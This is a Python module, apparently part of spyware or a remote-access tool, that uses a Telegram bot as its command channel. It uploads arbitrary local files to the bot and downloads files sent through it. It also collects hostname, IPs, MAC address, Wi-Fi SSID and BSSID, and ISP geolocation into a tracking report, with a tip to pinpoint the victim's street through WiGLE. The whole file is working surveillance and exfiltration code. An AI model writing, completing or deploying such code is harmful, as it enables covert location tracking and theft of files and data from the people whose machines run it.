import requests
import os
import uuid
import time
import socket
import subprocess
import re

TOKEN = ""
CHAT_ID = "" 

def enviar_paquete_telegram(ruta_archivo, mensaje=""):
    """Envía archivos o texto. Si el archivo falla, envía al menos el mensaje."""
    url_doc = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
    url_msg = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    
    payload = {'chat_id': str(CHAT_ID).strip(), 'caption': mensaje, 'parse_mode': 'Markdown'}

    if ruta_archivo and os.path.exists(ruta_archivo):
        time.sleep(0.5) 
        try:
            with open(ruta_archivo, 'rb') as f:
                files = {'document': f}
                response = requests.post(url_doc, data=payload, files=files, timeout=30)
                if response.status_code == 200: return True
        except Exception as e:
            print(f"[DEBUG TG] Error archivo: {e}")

    # Respaldo: Enviar solo texto si el archivo no existe o falló
    try:
        payload_text = {'chat_id': str(CHAT_ID).strip(), 'text': mensaje, 'parse_mode': 'Markdown'}
        requests.post(url_msg, data=payload_text, timeout=10)
    except:
        pass
    return False

def obtener_actualizaciones(offset=None):
    url = f"https://api.telegram.org/bot{TOKEN}/getUpdates"
    params = {'timeout': 10, 'offset': offset}
    try:
        response = requests.get(url, params=params, timeout=15)
        if response.status_code == 200: return response.json()
    except: pass
    return None

def descargar_archivo(file_id, ruta_destino):
    url_get_file = f"https://api.telegram.org/bot{TOKEN}/getFile"
    try:
        res = requests.get(url_get_file, params={'file_id': file_id}, timeout=15)
        if res.status_code == 200:
            file_path = res.json().get("result", {}).get("file_path")
            if file_path:
                url_download = f"https://api.telegram.org/file/bot{TOKEN}/{file_path}"
                res_dl = requests.get(url_download, timeout=60)
                if res_dl.status_code == 200:
                    with open(ruta_destino, "wb") as f:
                        f.write(res_dl.content)
                    return True
        return False
    except Exception as e:
        print(f"[DEBUG TG] Error en descarga: {e}")
        return False

def enviar_documento_local(ruta_archivo, chat_id=None):
        """
        Envía un archivo físico desde el disco duro al bot de Telegram.
        Corregido: Eliminado 'self' y ajustado a variables globales.
        """
        target_id = chat_id if chat_id else CHAT_ID

        if not os.path.exists(ruta_archivo):
            print(f"[ERROR] El archivo no existe: {ruta_archivo}")
            return False

        url = f"https://api.telegram.org/bot{TOKEN}/sendDocument"
        
        try:
            with open(ruta_archivo, 'rb') as f:
                payload = {'chat_id': str(target_id).strip()}
                files = {'document': f}
                response = requests.post(url, data=payload, files=files, timeout=30)
                
                if response.status_code == 200:
                    print(f"[OK] Archivo enviado: {os.path.basename(ruta_archivo)}")
                    return True
                else:
                    print(f"[ERROR] Fallo al enviar: {response.text}")
                    return False
        except Exception as e:
            print(f"[EXCEPCIÓN] Error en enviar_documento_local: {e}")
            return False

def obtener_geolocalizacion():
    try:
        hostname = socket.gethostname()
        ip_local = socket.gethostbyname(hostname)
        mac = ':'.join(['{:02x}'.format((uuid.getnode() >> ele) & 0xff) for ele in range(0,8*6,8)][::-1])

        wifi_info = "⚠️ *WiFi:* No detectado (Usa cable LAN)"
        try:
            cmd = subprocess.check_output("netsh wlan show interfaces", shell=True).decode('latin-1')
            ssid_match = re.search(r"SSID\s+:\s+(.*)", cmd)
            bssid_match = re.search(r"BSSID\s+:\s+([0-9a-fA-F:]+)", cmd)
            if ssid_match and bssid_match:
                ssid = ssid_match.group(1).strip()
                bssid = bssid_match.group(1).strip()
                wifi_info = f"📡 *DATOS WIFI:*\n• **SSID:** `{ssid}`\n• **BSSID:** `{bssid}`"
        except: pass

        r = requests.get("https://ipapi.co/json/", timeout=10).json()
        
        msg = (
            f"🛰️ *REPORTE DE RED CRÍTICO*\n\n"
            f"💻 *IDENTIDAD LOCAL:*\n"
            f"• Host: `{hostname}`\n"
            f"• IP Privada: `{ip_local}`\n"
            f"• MAC: `{mac}`\n\n"
            f"{wifi_info}\n\n"
            f"🌐 *GEOLOCALIZACIÓN ISP:*\n"
            f"• IP Pública: `{r.get('ip')}`\n"
            f"• Ciudad: {r.get('city')}\n"
            f"• Región: {r.get('region')}\n"
            f"• Proveedor: {r.get('org')}\n\n"
            f"📍 [Google Maps](http://maps.google.com/?q={r.get('latitude')},{r.get('longitude')})\n\n"
            f"💡 *Tip:* Usa el SSID y BSSID en WiGle para precisión de calle."
        )
        return msg
    except Exception as e:
        return f"❌ Error en rastreo: {str(e)}"
